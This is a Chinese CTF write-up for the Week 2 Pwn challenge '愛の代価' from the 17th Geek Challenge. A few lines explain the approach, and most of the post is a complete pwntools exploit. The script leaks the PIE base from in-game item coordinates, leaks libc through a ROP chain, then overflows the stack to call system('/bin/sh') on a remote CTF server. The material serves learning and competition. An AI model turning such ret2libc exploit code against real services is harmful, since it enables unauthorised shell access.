---
title: "愛の代価｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week2，愛の代価 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week2"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 9
challenge: "愛の代価"
discipline: "Pwn"
week: "Week2"
ShowToc: true
ShowPostNavLinks: true
---

这题可太有趣了哈哈哈

![愛の代価 解题截图 1](e6d034b7ef8c25dcee57a0ee88a2b915.png)

保护开满了，看伪代码：

![愛の代価 解题截图 2](96fe5d08e9d813356e8af5d31d9dc2d1.png)

这里，把main函数的真实地址拆开，以此作为物品坐标，这个可泄露PIE基址，而下图更是说明了我们不需要鸟这个cancary，程序都不崩溃的知只是去走了那个longjmp。

![愛の代価 解题截图 3](4f3aa64bd96f5967cf2546ecce5d9972.png)

PIE基址知道后我们又可以从而泄露libc基址，cancary也没有绕的必要

书读15次进入code模式可以栈溢出控制rip：

![愛の代価 解题截图 4](c5e84540d82d47e7406869c56b2a945d.png)

exp:

```python
from pwn import *

context(arch = 'amd64', os = 'Linux')
context.timeout = 30

e = ELF('./pwn')
libc = ELF('./libc.so.6')
io = remote('nc1.ctfplus.cn', 13746)

SHADOW = 0x200
MAIN = e.sym['main']
POP_RDI = e.sym['pop_rdi_gadget']
RET = e.sym['ret_gadget']
PUTS_PLT = e.plt['puts']
PUTS_GOT = e.got['puts']

BAG = b'  bag> '
MAIN_PROMPT = b'\n> '
LEN_PROMPT = '长度'.encode()
STAND = '你站在'.encode()
FOOT = '脚边躺着 '.encode()
DOT = '。'.encode()
END_MARK = '离开地牢'.encode()

ITEMS = ['福音魔法书', '多瑙的红素萤石', '凛月的水晶', '清透明月的顽石',
         '碧波翡翠', '避死之书', '被撕去多页的日记', '强效药水']
TBL = [0, 6, 5, 4, 3, 2, 1, 7]
IDX = [7, 6, 5, 4, 3, 2, 1, 0]

io.recvuntil(MAIN_PROMPT)
io.sendline(b'grab')
io.recvuntil(MAIN_PROMPT)
io.sendline(b'd')
io.recvuntil(MAIN_PROMPT)
io.sendline(b'grab')
io.recvuntil(MAIN_PROMPT)
io.sendline(b'a')
io.recvuntil(MAIN_PROMPT)

lines = []
n = 0
for row in range(16):
    for col in range(16):
        if n and n % 240 == 0:
            lines += [b'bag', b'use 7', b'back']
        lines.append(b'look')
        n += 1
        if col < 15:
            lines.append(b'd' if row % 2 == 0 else b'a')
            n += 1
    if row < 15:
        lines.append(b's')
        n += 1
lines.append(b'help')
io.send(b'\n'.join(lines) + b'\n')
data = io.recvuntil(END_MARK)
io.recvuntil(MAIN_PROMPT)

cells = {0: 0, 1: 6}
for seg in data.split(STAND)[1:]:
    lp = seg.find(b'(')
    rp = seg.find(b')', lp)
    fp = seg.find(FOOT)
    if lp < 0 or rp < 0 or fp < 0:
        continue
    xy = seg[lp + 1:rp].split(b',')
    if len(xy) != 2:
        continue
    x, y = int(xy[0].strip()), int(xy[1].strip())
    dp = seg.find(DOT, fp)
    name = seg[fp + len(FOOT):dp]
    for i, item in enumerate(ITEMS):
        if item.encode() in name:
            cells[y * 16 + x] = i
            break

placed = {}
cand = [None] * 8
for it, idx in zip(TBL, IDX):
    target = 0
    for c, v in cells.items():
        if v == it:
            target = c
            break
    cs = []
    for b in range(256):
        x, y = b >> 4, b & 0xf
        while y * 16 + x in placed:
            x = (x + 1) & 15
            if x == 0:
                y = (y + 1) & 15
        if y * 16 + x == target:
            cs.append(b)
    placed[target] = it
    cand[idx] = cs

cand[0] = [b for b in cand[0] if b == (MAIN & 0xff)]
cand[1] = [b for b in cand[1] if b & 0xf == (MAIN >> 8) & 0xf]
cand[5] = [b for b in cand[5] if b in (0x55, 0x56)]
cand[6] = [b for b in cand[6] if b == 0]
cand[7] = [b for b in cand[7] if b == 0]

combos = [b'']
for c in cand:
    combos = [pre + p8(v) for pre in combos for v in c]

pie = 0
for raw in combos:
    v = u64(raw) - MAIN
    if v & 0xfff == 0 and 0x555555554000 <= v < 0x565555554000:
        pie = v
        break

io.sendline(b'bag')
io.recvuntil(BAG)
for _ in range(15):
    io.sendline(b'use 1')
    io.recvuntil(BAG)

pop_rdi = POP_RDI + pie
ret = RET + pie
puts_plt = PUTS_PLT + pie
puts_got = PUTS_GOT + pie
main_addr = MAIN + pie

rop_chain = flat(puts_got, ret, puts_plt, ret, main_addr)
payload = b'A' * SHADOW + p64(0x4141414141414141) + p64(0) * 4 + p64(pop_rdi) + rop_chain
io.sendline(b'code')
io.recvuntil(LEN_PROMPT)
io.sendline(str(len(payload)).encode())
io.send(payload)

leak = io.recvuntil(b'\n')[3:9]
puts_addr = u64(leak.ljust(8, b'\x00'))
libc_base = puts_addr - libc.sym['puts']

io.recvuntil(MAIN_PROMPT)
io.sendline(b'grab')
io.recvuntil(MAIN_PROMPT)
io.sendline(b'bag')
io.recvuntil(BAG)

system_addr = libc_base + libc.sym['system']
binsh = libc_base + next(libc.search(b'/bin/sh\x00'))
rop_chain = flat(binsh, ret, system_addr)
payload = b'A' * SHADOW + p64(0x4141414141414141) + p64(0) * 4 + p64(pop_rdi) + rop_chain
io.sendline(b'code')
io.recvuntil(LEN_PROMPT)
io.sendline(str(len(payload)).encode())
io.send(payload)

io.interactive()
```
